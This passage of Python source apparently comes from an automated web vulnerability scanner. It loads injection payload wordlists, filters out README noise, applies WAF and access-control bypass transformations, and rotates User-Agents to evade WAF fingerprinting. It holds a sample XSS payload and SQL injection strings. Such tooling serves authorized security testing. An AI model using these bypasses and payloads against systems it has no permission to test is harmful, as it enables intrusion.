        # (e.g. "* [Blind Exploitation](#blind-...)" sent as XPath injection).
        # The post-line filter in load_payloads_from_files() also drops
        # markdown-looking lines for defence in depth on any .md still linked
        # through explicit file paths.
        text_extensions = ['.txt', '.fuzz', '.list', '.wordlist', '.payloads']
        ignore_extensions = ['.jpg', '.png', '.gif', '.zip', '.tar', '.gz', '.exe', '.dll', '.py', '.sh', '.md']

        filename_lower = filename.lower()

        if any(filename_lower.endswith(ext) for ext in ignore_extensions):
            return False

        if any(filename_lower.endswith(ext) for ext in text_extensions):
            return True

        if '.' not in filename:
            return True

        return False

    def load_payloads_from_files(self, file_paths, max_payloads=200):
        """
        Carica payload da lista di file e deduplica.

        Issue #104: aggiunto filtro markdown-aware per scartare righe
        di TOC/heading/code-fence che leakavano da README.md (PayloadsAllThe
        Things, SecLists). Esempi di cosa veniva iniettato come payload:
            * [Blind Exploitation](#blind-exploitation)
            * [Harshal35/XmlChor](https://github.com/...)
            ## XPath Injection
            ```python

        Args:
            file_paths: Lista di path ai file wordlist
            max_payloads: Massimo numero payload da ritornare

        Returns:
            Lista di payload deduplicati
        """
        payloads = []

        for filepath in file_paths:
            try:
                # Issue #136: Markdown source files carry a lot of prose /
                # tables / images around the actual payloads. Convention in
                # PayloadsAllTheThings is strict: every real payload lives
                # inside a ```…``` fenced code block. For .md files we
                # therefore extract ONLY fenced-block content and let the
                # existing filters do the rest. Non-.md files (fuzzdb /
                # seclists .txt) are parsed unchanged.
                is_markdown = str(filepath).lower().endswith('.md')
                inside_fence = False

                with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
                    for line in f:
                        raw = line.rstrip('\n')
                        stripped = raw.strip()

                        if is_markdown:
                            # Fence delimiter — the fence line itself is never
                            # a payload; it only toggles the state.
                            if self._MD_FENCE_RE.match(stripped):
                                inside_fence = not inside_fence
                                continue
                            if not inside_fence:
                                continue

                        line = stripped

                        if not line or line.startswith('#'):
                            continue

                        if len(line) > 10000:
                            continue

                        special_chars = sum(1 for c in line if not c.isprintable())
                        if special_chars > len(line) * 0.3:
                            continue

                        if self._looks_like_markdown_noise(line):
                            continue

                        line = self._substitute_wordlist_placeholders(line)

                        payloads.append(line)

            except Exception:
                pass

        payloads = sorted(set(payloads))

        return payloads[:max_payloads]

    # Markdown-noise patterns compiled once at class load.
    # Issue #104: a line matching any of these is almost certainly README
    # prose, not an injection payload. Issue #134 extends the set to catch
    # link-list items WITH a descriptive suffix, numbered lists, blockquotes
    # and unsubstituted template placeholders that previously leaked through
    # (observed on PayloadsAllTheThings/XPATH Injection/README.md).
    # The gate stays conservative — only unambiguous non-payload structure
    # is dropped; genuine payloads that happen to contain brackets or
    # markdown-like characters pass through unchanged.
    # No end-anchor on link-list: catches `* [Tool](https://x) - descrizione`.
    _MD_LIST_LINK_RE = re.compile(r'^\s*[-*+]\s+\[[^\]]+\]\([^)]+\)')
    _MD_HEADING_RE = re.compile(r'^\s*#{1,6}\s+\S')                  # ## Heading
    _MD_FENCE_RE = re.compile(r'^\s*```')                            # ``` or ```python
    _MD_URL_LINE_RE = re.compile(r'^\s*(https?://|\[.+\]\(https?://)') # bare URL line
    # Numbered list: `1. Size of a string`. The letter-only follow-up avoids
    # eating payloads that start with a digit like `1' OR 1=1`.
    _MD_NUMBERED_LIST_RE = re.compile(r'^\s*\d+\.\s+[A-Za-z]')
    # Blockquote: `> Some text`. Requires space + non-whitespace after `>`;
    # HTML/XPath payloads don't open with that shape.
    _MD_BLOCKQUOTE_RE = re.compile(r'^\s*>\s+\S')

    # Unsubstituted template placeholders — the payload as-is can never
    # trigger a real XPath/SQLi because these tokens aren't interpreted by
    # any target. Keeping them in the request wastes a slot per batch.
    _TEMPLATE_PLACEHOLDER_RE = re.compile(
        r'\b(?:CHAR_HERE|SIZE_INT|INT_ORD_\w*|'
        r'__TIME__|__INT__|__COLUMN__|__TABLE__|__DBMS__)\b'
    )
    # Source-code concatenation syntax like `" +vuln_var1+ "` — a snippet
    # straight out of a PoC, not a payload the scanner can send unchanged.
    _CONCAT_VAR_RE = re.compile(r'["\']\s*\+\s*\w+\s*\+\s*["\']')

    # Prose detection: a sentence has >= 3 words AND contains zero of the
    # characters that any injection payload for the supported classes
    # (SQLi / XSS / XPath / NoSQLi / LFI / SSTI) ends up using. Real
    # payloads always carry at least one of those glyphs, so a prose
    # sentence like "Similar to SQL injection:" slips through while
    # genuine payloads sail past unchanged.
    _INJECTION_CHARS = frozenset("'\"<>(){}[]=*/@;|&$`\\")

    def _looks_like_markdown_noise(self, line: str) -> bool:
        """True iff the line is unmistakably README/markdown structure or
        a template-only pseudo-payload. Conservative: unknown lines kept."""
        if self._MD_LIST_LINK_RE.match(line):
            return True
        if self._MD_HEADING_RE.match(line):
            return True
        if self._MD_FENCE_RE.match(line):
            return True
        if self._MD_URL_LINE_RE.match(line):
            return True
        if self._MD_NUMBERED_LIST_RE.match(line):
            return True
        if self._MD_BLOCKQUOTE_RE.match(line):
            return True
        if self._TEMPLATE_PLACEHOLDER_RE.search(line):
            return True
        if self._CONCAT_VAR_RE.search(line):
            return True
        if self._looks_like_prose(line):
            return True
        return False

    def _looks_like_prose(self, line: str) -> bool:
        """Conservative prose test: the line is long enough to be a
        sentence, carries no injection-syntax glyph, and has at least three
        space-separated words. Any real payload for the supported classes
        brings in at least one glyph from ``_INJECTION_CHARS`` and therefore
        passes this gate unharmed."""
        if len(line) < 15:
            return False
        if any(c in self._INJECTION_CHARS for c in line):
            return False
        if len(line.split()) < 3:
            return False
        return True


class DiscoveryWordlistMapper:
    """Map detected technologies to appropriate discovery wordlists"""
    
    def __init__(self, base_paths):
        self.base_paths = base_paths
        self.discovery_map = {
            'generic': [
                'SecLists/Discovery/Web-Content/common.txt',
                'SecLists/Discovery/Web-Content/quickhits.txt',
                'SecLists/Discovery/Web-Content/raft-small-directories.txt',
                'SecLists/Discovery/Web-Content/raft-small-files.txt'
            ],
            'wordpress': [
                'SecLists/Discovery/Web-Content/CMS/wordpress.txt',
                'SecLists/Discovery/Web-Content/CMS/wp-plugins.fuzz.txt'
            ],
            'drupal': [
                'SecLists/Discovery/Web-Content/CMS/Drupal.txt'
            ],
            'joomla': [
                'SecLists/Discovery/Web-Content/CMS/joomla-plugins.fuzz.txt'
            ],
            'php': [
                'SecLists/Discovery/Web-Content/PHP.fuzz.txt',
                'SecLists/Discovery/Web-Content/Common-PHP-Filenames.txt'
            ],
            'asp.net': [
                'SecLists/Discovery/Web-Content/IIS.fuzz.txt'
            ],
            'java': [
                'SecLists/Discovery/Web-Content/tomcat.txt'
            ],
            'python': [
                'SecLists/Discovery/Web-Content/django.txt'
            ],
            'api': [
                'SecLists/Discovery/Web-Content/api/api-endpoints.txt'
            ]
        }
    
    def get_wordlists(self, technology):
        """Get wordlists for a specific technology"""
        wordlists = []
        
        if technology in self.discovery_map:
            for wordlist_path in self.discovery_map[technology]:
                # Try each base path
                for base_name, base_path in self.base_paths.items():
                    # Fix case sensitivity for SecLists
                    if base_name == 'seclists':
                        wordlist_path = wordlist_path.replace('SecLists/', '')
                    
                    full_path = os.path.join(base_path, wordlist_path)
                    if os.path.exists(full_path):
                        wordlists.append({
                            'path': full_path,
                            'source': base_name,
                            'technology': technology
                        })
                        break
        
        return wordlists


class BypassManager:
    """Manage and apply bypasses from application_traceroute with technology stack"""
    
    def __init__(self, bypass_file=None):
        self.bypasses = []
        self.validated_bypasses = []
        self.technology_stack = {}
        self.infrastructure = {}
        
        if bypass_file:
            self.load_bypasses_from_json(bypass_file)
    
    def load_bypasses_from_json(self, filename):
        """Load bypasses from application_traceroute JSON output"""
        try:
            with open(filename, 'r') as f:
                data = json.load(f)
            
            # Extract technology stack (NEW FORMAT)
            self.technology_stack = data.get('technology_stack', {})
            
            # Extract infrastructure details
            self.infrastructure = {
                'chain': data.get('infrastructure_chain', []),
                'fingerprints': data.get('infrastructure_fingerprints', {}),
                'discrepancies': data.get('discrepancies_found', [])
            }
            
            self.bypasses = data.get('bypasses', [])
            
            # Filter only validated bypasses
            self.validated_bypasses = [
                bypass for bypass in self.bypasses 
                if bypass.get('validated', False)
            ]
            
            logger.info(f"Loaded technology stack: {self.technology_stack}")
            logger.info(f"Loaded infrastructure: {self.infrastructure['chain']}")
            logger.info(f"Loaded {len(self.bypasses)} total bypasses, {len(self.validated_bypasses)} validated")
            
            if self.validated_bypasses:
                for bypass in self.validated_bypasses:
                    logger.info(f"  ✅ {bypass['type']}: {bypass['description']}")
            else:
                logger.warning("No validated bypasses found in file")
                
        except Exception as e:
            logger.error(f"Failed to load bypasses from {filename}: {e}")
    
    def apply_bypass_to_request(self, url, bypass, payload="", method="GET"):
        """Apply a specific bypass to a request.

        Priority for URL/method resolution:
        1. bypass['target']  — set by traceroute serializer, already contains the
           transformed path (e.g. /ftp/eastere.gg%2500.md)
        2. bypass['curl_data']['path'] — legacy format used by older handlers
        3. The caller-supplied `url` — unmodified fallback

        bypass['method'] always overrides the caller-supplied `method`.
        """
        try:
            parsed = urlparse(url)

            # Resolve effective URL and method from bypass metadata first
            effective_url = bypass.get('target') or url
            effective_method = bypass.get('method') or method

            # Build request parameters
            request_params = {
                'url': effective_url,
                'method': effective_method,
                'timeout': 10,
                'verify': False,
                'allow_redirects': True
            }

            # Apply bypass based on the canonical category resolved from the
            # (drift-prone) `type` label, so producer labels like 'Path
            # Normalization' / 'Buffer Boundary' reach the right handler (D3/D4).
            category = bypass_types.resolve_category(bypass.get('type', ''))

            # Apply bypass based on category
            if category == bypass_types.METHOD_CONFUSION:
                # Method is already set via effective_method above.
                # Keep the caller's URL (with its injected parameters) intact —
                # the only change is the HTTP method.
                request_params['url'] = url

            elif category in (bypass_types.NESTED_ENCODING, bypass_types.ENCODING_CONFUSION):
                # The bypass suffix (e.g. %2500.md) must be inserted between the
                # path and the query string of the caller's URL so that injected
                # parameters are preserved.
                #
                # Two contexts:
                # A) Crawl path (no query string on url): use bypass['target'] directly
                # B) Vuln scanner (url already has ?param=payload): insert suffix
                #    before the query string
                parsed_caller = urlparse(url)
                if parsed_caller.query:
                    # Context B — extract suffix from bypass target
                    bypass_target = bypass.get('target', '')
                    parsed_bypass = urlparse(bypass_target)
                    # suffix is the part appended to the original path in bypass target
                    orig_path = parsed.path   # caller's clean path
                    bypass_path = parsed_bypass.path
                    suffix = bypass_path[len(orig_path):] if bypass_path.startswith(orig_path) else ''
                    new_path = orig_path + suffix
                    request_params['url'] = parsed_caller._replace(path=new_path).geturl()
                else:
                    # Context A — use the pre-built bypass target URL
                    request_params['url'] = bypass.get('target') or url

            elif category == bypass_types.UNICODE:
                # Unicode path bypass
                if 'path' in bypass['curl_data']:
                    bypass_path = bypass['curl_data']['path']
                    request_params['url'] = f"{parsed.scheme}://{parsed.netloc}{bypass_path}"
                    if payload:
                        if '?' in request_params['url']:
                            request_params['url'] += f"&payload={urllib.parse.quote(payload)}"
                        else:
                            request_params['url'] += f"?payload={urllib.parse.quote(payload)}"
            
            elif category == bypass_types.ENCODING:
                # Base64 or other encoding bypass
                if 'path' in bypass['curl_data']:
                    bypass_path = bypass['curl_data']['path']
                    if bypass_path.startswith('/?path='):
                        if payload:
                            encoded_payload = base64.b64encode(payload.encode()).decode()
                            request_params['url'] = f"{parsed.scheme}://{parsed.netloc}/?path={encoded_payload}"
                        else:
                            request_params['url'] = f"{parsed.scheme}://{parsed.netloc}{bypass_path}"
                    else:
                        request_params['url'] = f"{parsed.scheme}://{parsed.netloc}{bypass_path}"
                        if payload:
                            if '?' in request_params['url']:
                                request_params['url'] += f"&payload={urllib.parse.quote(payload)}"
                            else:
                                request_params['url'] += f"?payload={urllib.parse.quote(payload)}"
            
            elif category == bypass_types.PATH:
                # Path traversal bypass
                if 'path' in bypass['curl_data']:
                    bypass_path = bypass['curl_data']['path']
                    request_params['url'] = f"{parsed.scheme}://{parsed.netloc}{bypass_path}"
                    if payload:
                        if '?' in request_params['url']:
                            request_params['url'] += f"&payload={urllib.parse.quote(payload)}"
                        else:
                            request_params['url'] += f"?payload={urllib.parse.quote(payload)}"
            
            elif category == bypass_types.BUFFER:
                # Buffer overflow bypass with large headers
                if 'headers' in bypass['curl_data']:
                    request_params['headers'] = bypass['curl_data']['headers'].copy()
                    if payload:
                        if '?' in url:
                            request_params['url'] = f"{url}&payload={urllib.parse.quote(payload)}"
                        else:
                            request_params['url'] = f"{url}?payload={urllib.parse.quote(payload)}"

            elif category == bypass_types.ANCHOR_TAG:
                # Inject the mutated <a> tag as POST body parameter.
                # The bypass stores the mutated anchor tag in bypass['payload'];
                # if caller also supplied a payload we wrap it inside the anchor href.
                anchor_payload = bypass.get('payload', '<a href="javascript:alert(1)">x</a>')
                if payload:
                    # Replace the first occurrence of the alert(1) placeholder with the
                    # caller's payload. No URL-encoding here: urlencode() below handles
                    # transport encoding for POST, and quote() handles GET params.
                    anchor_payload = anchor_payload.replace('alert(1)', payload, 1)
                curl_data = bypass.get('curl_data', {})
                bm = curl_data.get('method', 'POST')
                if bm == 'GET':
                    sep = '&' if '?' in url else '?'
                    request_params['url'] = f"{url}{sep}q={urllib.parse.quote(anchor_payload, safe='')}"
                    request_params['method'] = 'GET'
                else:
                    request_params['method'] = 'POST'
                    request_params['data'] = urllib.parse.urlencode(
                        {'input': anchor_payload, 'q': anchor_payload}
                    )
                    if 'headers' not in request_params:
                        request_params['headers'] = {}
                    request_params['headers']['Content-Type'] = (
                        'application/x-www-form-urlencoded'
                    )

            elif category == bypass_types.CONTENT_TYPE:
                # Access bypass via Content-Type confuso: mantiene l'URL vietato,
                # imposta l'header Content-Type + metodo dal bypass (e un body di
                # probe). Usato nel crawl path (403 retry), access-only.
                request_params['headers'] = dict(bypass.get('headers') or {})
                ct = bypass.get('content_type') or request_params['headers'].get('Content-Type')
                if ct:
                    request_params['headers']['Content-Type'] = ct
                request_params['method'] = bypass.get('method', 'POST')
                request_params['url'] = url
                request_params.setdefault('data', 'test')

            else:
                # Unrecognized bypass category: the specific transformation is NOT
                # applied here. Log it so this silent degradation is visible (D3).
                logger.warning(
                    "Bypass type %r has no handler — applying payload without the "
                    "bypass transformation", bypass.get('type')
                )
                # Generic fallback - just add payload to URL
                if payload:
                    if '?' in url:
                        request_params['url'] = f"{url}&payload={urllib.parse.quote(payload)}"
                    else:
                        request_params['url'] = f"{url}?payload={urllib.parse.quote(payload)}"

            return request_params
            
        except Exception as e:
            logger.error(f"Error applying bypass {bypass['type']}: {e}")
            return None


class SmartCrawler:
    """Advanced web crawler with JS analysis and smart endpoint discovery"""

    # Dedicated throughput for endpoint discovery (HEAD existence probes only).
    # Higher than the attack-testing rate because these requests are cheap and
    # low-sensitivity; still WAF-aware down to the floor (see check_endpoint).
    _DISCOVERY_REQUESTS_PER_SECOND = 10
    _DISCOVERY_MIN_RATE = 2
    # Existence probes get a short timeout — a path that does not answer quickly
    # is not worth waiting 5 s for, especially across 1000 paths.
    _DISCOVERY_TIMEOUT = 3
    # Tarpit guard: if, past a minimum sample, most probes are timing out, the
    # target is stonewalling (vulnbank.org did exactly this) — abort discovery
    # instead of grinding through every remaining path.
    _DISCOVERY_MIN_SAMPLE = 30
    _DISCOVERY_MAX_TIMEOUT_RATIO = 0.6

    # Vulnerability types the crawler can actively test (have payloads/probes).
    TESTABLE_VULN_TYPES = frozenset({
        'xss', 'sqli', 'lfi', 'rce', 'ssti', 'xxe', 'ssrf', 'crlf',
        'open_redirect', 'xpath', 'nosqli', 'ldapi', 'rfi',
        # Per-endpoint one-shot context detectors — exposed to the same
        # --<type> inclusion / -X <type> exclusion grammar as the payload-
        # driven family. Default (no flag) keeps testing all of them.
        'prototype_pollution', 'cors', 'mass_assignment',
    })

    # Class-level default so stub test crawlers created with ``__new__`` (which
    # skip the full __init__) still see a usable per-request timeout. The
    # instance attribute set by __init__ (issue #71) shadows this for real runs.
    http_timeout = 10

    def __init__(self, target_url, max_depth=3, max_pages=1000, verbose=False, auth_config=None, debug_mode=False,
                 enabled_vuln_types=None, path_scope=False, requests_per_second=3, max_workers=5,
                 http_timeout=10, legacy_trusts_reflection=False, sqlmap_timeout=300,
                 resume_input_path=None, resume_output_path=None, resume_save_every=10,
                 learning_profile=None, engagement=None):
        self.target_url = target_url.rstrip('/')
        # Issue #125: scan-session resume. These are paths; the actual state
        # load happens in run() (when the queue/visited are about to be seeded)
        # and the periodic save is driven from the main crawl loop. Keeping
        # the paths as plain attributes means stub crawlers (used in tests via
        # __new__) see them as None by default.
        self.resume_input_path = resume_input_path
        self.resume_output_path = resume_output_path
        # Minimum pages between two periodic saves (I/O budget). 10 ≈ one save
        # per ~2-3 pages of real work on typical runs; small enough that a
        # crash loses little progress, large enough that fsync cost is amortized.
        self.resume_save_every = max(1, int(resume_save_every))
        self._resume_last_save_at = 0  # pages_processed at last save
        # Recon snapshot cached by the orchestrator so resume can skip the
        # traceroute phase (already-completed work). Empty defaults keep
        # standalone crawler runs (no orchestrator) backward-compatible.
        self._resume_recon_stack: dict = {}
        self._resume_recon_bypasses: list = []
        self.parsed_url = urlparse(target_url)
        self.max_depth = max_depth
        self.max_pages = max_pages
        self.verbose = verbose
        self.debug_mode = debug_mode
        # Issue #71: configurable per-request timeout. Default 10s preserves
        # legacy behaviour; raise it for slow targets (WAF'd / high-latency)
        # instead of fighting read-timeout retries that only burn scan budget.
        self.http_timeout = max(1, int(http_timeout))
        # Issue #95: by default, the legacy "payload reflected + response
        # diverges from baseline" heuristic does NOT override a Verifier
        # verdict of "no" when the reflection was observed and classified as
        # inert (encoded / RCDATA / JS-string). Set to True to restore the
        # pre-5.18.4 behaviour (escape hatch for debug / FN investigation).
        self.legacy_trusts_reflection = bool(legacy_trusts_reflection)
        self.sqlmap_timeout = max(30, int(sqlmap_timeout))
        # Issue #103: one-shot hint about --legacy-trusts-reflection on first
        # verifier-gated suppression per-run. Keeps the verbose output clean
        # after the first occurrence.
        self._verifier_gate_hint_shown = False
        self.visited_urls = set()

        # Which vulnerability types to test. None = all (default, unchanged
        # behaviour). A set restricts testing to those types; the per-parameter
        # prediction gating is preserved, so e.g. --xss still only tests params
        # that can be afflicted by XSS. Set via --xss/--ssti/... and -X/--exclude.
        self.enabled_vuln_types = (
            {t.lower() for t in enabled_vuln_types}
            if enabled_vuln_types is not None else None
        )

        # Path-scope: when True, crawling stays UNDER the start URL's path prefix
        # (e.g. start /reflected/index.html -> only /reflected/* is crawled, never
        # / or sibling subtrees). Lets you test "from this URL downward" without
        # the crawler wandering back to the home page. See _scope_prefix().
        self.path_scope = path_scope

        # Initialize vulnerability logger FIRST (creates output directory)
        self.vuln_logger = VulnerabilityLogger(target_url)
        self.results_dir = self.vuln_logger.output_dir  # Store for other outputs
        # NB: the startup banner (results dir, OOB, selection, wordlist) is
        # printed as one aligned "Scan configuration" section in main() after
        # construction, so the output stays uniform instead of interleaving
        # these notices with log lines.

        # Initialize debug logger if debug mode enabled (uses same directory)
        self.debug_logger = None
        if debug_mode and DEBUG_LOGGER_AVAILABLE:
            # Status is reported once in the startup "Debug" row (main()); no
            # ad-hoc print here, to avoid the duplicate line.
            self.debug_logger = DebugLogger(output_dir=self.results_dir, enabled=True)
        elif debug_mode and not DEBUG_LOGGER_AVAILABLE:
            print("  ⚠ Debug mode requested but debug_logger module not available")

        # Initialize vulnerability verifier with learning
        self.vuln_verifier = None
        if VERIFIER_AVAILABLE:
            self.vuln_verifier = VulnerabilityVerifier(enable_learning=True)
        else:
            print("  ⚠ Vulnerability verifier not available - using basic detection")

        # Out-of-band (interactsh) confirmation for blind RFI/SSRF.
        # Registered in the background at scan start (M1) so the first RFI/SSRF
        # parameter does not stall on the ~15s registration; a Null/absent
        # provider means OOB is off and every OOB path is a no-op.
        self.oob_provider = get_default_oob_provider() if OOB_AVAILABLE else None
        self._oob_domain = None          # None=not tried, ''=unavailable, else domain
        self._oob_canaries = {}          # token -> {endpoint, param, vuln_type}
        # CSRF candidates collected during the scan, forged in the isolated
        # final phase (_finalize_csrf) so they never perturb the other tests.
        self._csrf_candidates = []
        self._csrf_candidate_keys = set()
        self._oob_registered = threading.Event()
        self._oob_register_started = False
        self._oob_unavailable_warned = False
        # Availability flag read by the main() banner (printed there, not here).
        self._oob_available = bool(
            self.oob_provider is not None and getattr(self.oob_provider, 'available', False))

        # Initialize payload mutation engine
        self.mutation_engine = None
        if MUTATION_ENGINE_AVAILABLE:
            self.mutation_engine = PayloadMutationEngine()

        # Initialize native detector (pure Python, no external tools)
        self.native_detector = None
        if NATIVE_DETECTOR_AVAILABLE:
            self.native_detector = VulnDetector(timeout=10, verify_ssl=False)
        else:
            print("  ⚠ Native detector not available - using wordlist-based detection only")

        # Ctrl+C skip mechanism: press once to skip current test, twice quickly to quit
        self._skip_current_test = False
        self._last_sigint_time = 0
        self._original_sigint_handler = None

        # Sistema di deduplicazione avanzato
        # Traccia parametri testati per evitare test ridondanti su URL diversi
        # Chiave: (param_name, vuln_type) -> valore: set di URL dove è stato testato
        self.tested_params_vulns = {}

        # Backward compatibility (deprecated but kept for now)
        self.tested_dynamic_params = set()
        self.tested_path_segments = set()
        self.tested_query_params = set()
        self.tested_hash_params = set()
        self.tested_form_params = set()

        # Queue con limite per evitare OOM con discovery aggressivo
        self.url_queue = queue.Queue(maxsize=5000)
        self.endpoints = []
        self.forms = []
        # vuln_logger already initialized at top of __init__

        # Inizializza rate limiter e performance monitor
        self.rate_limiter = RateLimiter(requests_per_second=requests_per_second, jitter=0.4)
        # Parallel workers for probes/payloads. The global rate limiter still
        # bounds total throughput; workers overlap the network latency up to
        # that rate. Both are tunable via --rps / --workers (default 3/5 stays
        # polite for WAF-protected targets; raise them for robust test targets).
        self._probe_workers = max(1, max_workers)
        self.performance_monitor = PerformanceMonitor()

        # Endpoint discovery fires only lightweight HEAD existence probes — far
        # cheaper and less sensitive than attack payloads — so it runs on its
        # own, faster limiter instead of being serialised by the aggressive
        # testing throttle (3 req/s made 1000 paths take ~6 min). It stays
        # WAF-aware: a 429/503 from the target halves this rate toward the
        # floor (see check_endpoint / _next_discovery_rate).
        self.discovery_rate_limiter = RateLimiter(
            requests_per_second=self._DISCOVERY_REQUESTS_PER_SECOND, jitter=0.4
        )

        # Concurrency for per-parameter payload testing. Up to ~150 payloads are
        # tested per parameter; doing that serially pays a full network RTT each
        # time (the dominant cost on slow/WAF'd targets). The shared rate limiter
        # still bounds total throughput, so this is a latency win, not a flood.
        self._payload_workers = max(1, max_workers)

        # Hash set per payload validation (evita test duplicati)
        self.tested_payloads_hash = set()

        # Circuit breaker: skip (URL, param) tuples after repeated failures.
        # Issue #91: was URL-wide — a single parameter's timeouts shut down
        # testing on EVERY other parameter of the same URL, silently. Now the
        # circuit is per (url, param) with a half-open reset after
        # _CIRCUIT_HALF_OPEN_SEC seconds, so a transient WAF spike doesn't
        # throw away the rest of the scan on that page.
        self._circuit_error_counts = {}      # (url, param) -> consecutive errors
        self._circuit_broken = {}            # (url, param) -> fired-at timestamp
        self._circuit_skipped_counts = {}    # (url, param) -> payloads silently skipped
        self._CIRCUIT_BREAKER_THRESHOLD = 3  # trip after N consecutive errors
        self._CIRCUIT_HALF_OPEN_SEC = 120    # try again after this many seconds

        # Issue #74: per-parameter WAF-block tracking for sustained-block
        # early-exit. Once anti-WAF payloads have also failed (N consecutive
        # 403/406/429 on the same parameter), finish that parameter instead
        # of paying for the full 150-payload list → 403 → rate halved → slow.
        self._waf_block_counts = {}         # (url, param) -> consecutive WAF blocks
        self._waf_blocked_params = set()    # (url, param) marked as blocked_unconfirmed
        self._WAF_PARAM_EARLY_EXIT = 20     # consecutive WAF blocks per param

        # Global scan timeout (default: 60 minuti)
        self.max_runtime = 3600  # seconds
        self._scan_start_time = None

        # WAF/block detection globale (solo crawling, NON payload testing)
        self._consecutive_blocks = 0  # contatore 403/429 consecutivi
        self._BLOCK_DETECTION_THRESHOLD = 25  # dopo N blocchi consecutivi → rallenta
        self._BLOCK_ABORT_THRESHOLD = 80  # dopo N blocchi consecutivi → abort
        self._total_blocks = 0  # totale blocchi nella sessione
        self._waf_detected = False

        # Issue #80: catch-all redirect-into-block detection.
        # Target that 302s nearly every request to one decoy URL that
        # returns 401/403 would make the crawler grind for ~200s before
        # the generic 80-consecutive-blocks threshold fired. Tracks
        # distinct source URLs that converged to the same blocking URL.
        # When K unique sources → same final URL → classify as
        # catch-all decoy and abort within a handful of requests.
        self._redirect_decoy_sources: dict = {}   # final_blocking_url -> set(source_url)
        self._CATCHALL_DECOY_THRESHOLD = 5         # distinct sources before abort
        self._catchall_decoy_tripped = False

        # Global error tracking per abort automatico
        self._global_error_count = 0
        self._GLOBAL_ERROR_ABORT_THRESHOLD = 300  # abort dopo N errori totali

        # ⚡ REGEX PRECOMPILATE per evitare ricompilazione ripetuta
        self._compile_regex_patterns()

        # Setup session with retry strategy
        base_session = TimeoutSession()

        # Retry strategy: cheap and bounded. The old total=3 + backoff_factor=1
        # turned a single hung read into ~40s of retries, which (per parameter,
        # per payload) dominated scan time. Cap reads to one retry with small
        # backoff, and do NOT retry 429 — that is a WAF block, already handled by
        # the adaptive rate throttle; retrying it just burns time.
        retry_strategy = Retry(
            total=2,
            connect=2,
            read=1,
            backoff_factor=0.3,
            status_forcelist=[500, 502, 503, 504],
            raise_on_status=False,
        )
        adapter = HTTPAdapter(max_retries=retry_strategy)
        base_session.mount("http://", adapter)
        base_session.mount("https://", adapter)

        # Wrap with DebugSession if debug mode is enabled
        if self.debug_logger:
            self.session = DebugSession(base_session, self.debug_logger)
        else:
            self.session = base_session

        # Rotating User-Agents - expanded pool to avoid WAF fingerprinting
        self.user_agents = [
            # Chrome - Windows
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
            # Chrome - macOS
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2_1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            # Chrome - Linux
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
            # Firefox - Windows
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0',
            # Firefox - macOS
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 14.2; rv:121.0) Gecko/20100101 Firefox/121.0',
            # Firefox - Linux
            'Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0',
            'Mozilla/5.0 (X11; Linux x86_64; rv:120.0) Gecko/20100101 Firefox/120.0',
            # Edge
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0',
            # Safari
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15',
            # Mobile Safari
            'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1',
        ]
        
        # Set initial headers
        self._rotate_user_agent()
        
        # Initialize components
        self.tech_detector = TechnologyDetector()
        self.param_analyzer = ParameterAnalyzer()
        
        # Set default base paths - auto-discover if default dir exists
        self.default_base_paths = {
            'fuzzdb': '/usr/share/wordlists/fuzzdb',
            'payloads': '/usr/share/wordlists/PayloadsAllTheThings',
            'seclists': '/usr/share/wordlists/SecLists'
        }
        # Auto-discover additional wordlist directories from common base paths
        for base_dir in ['/usr/share/wordlists', os.path.expanduser('~/wordlists')]:
            if os.path.isdir(base_dir):
                for d in os.listdir(base_dir):
                    full = os.path.join(base_dir, d)
                    if os.path.isdir(full) and not d.startswith('.'):
                        key = d.lower().replace('-', '_').replace(' ', '_')
                        if key not in self.default_base_paths:
                            self.default_base_paths[key] = full
        
        self.wordlist_mapper = WordlistMapper(self.default_base_paths)
        self.discovery_mapper = DiscoveryWordlistMapper(self.default_base_paths)
        
        # Initialize behavioral engine
        self.behavioral_engine = BehavioralContextEngine()
        
        # Initialize authentication with debug logger
        self.auth_manager = AuthenticationManager(debug_logger=self.debug_logger)
        if auth_config:
            auth_result = self.auth_manager.setup_authentication(self.session, auth_config)
            # Sync session cookies with native detector after authentication
            if auth_result and self.native_detector:
                self._sync_native_detector_cookies()

        # Bypass manager - will be set if bypass file provided
        self.bypass_manager = None

        # Issue #69: `evasion_provider` / `_evasion_derived` / `_evasion_lock`
        # / `_ensure_evasion_for` were the scaffolding for #49 (on-demand
        # WAF evasion bridge from crawler to traceroute). After PATH/vuln
        # bypass taxonomy split (commit 569a1dd) there are zero production
        # callers of `_ensure_evasion_for` → the attributes and the method
        # are dead wiring, removed here. The EvasionProvider class itself
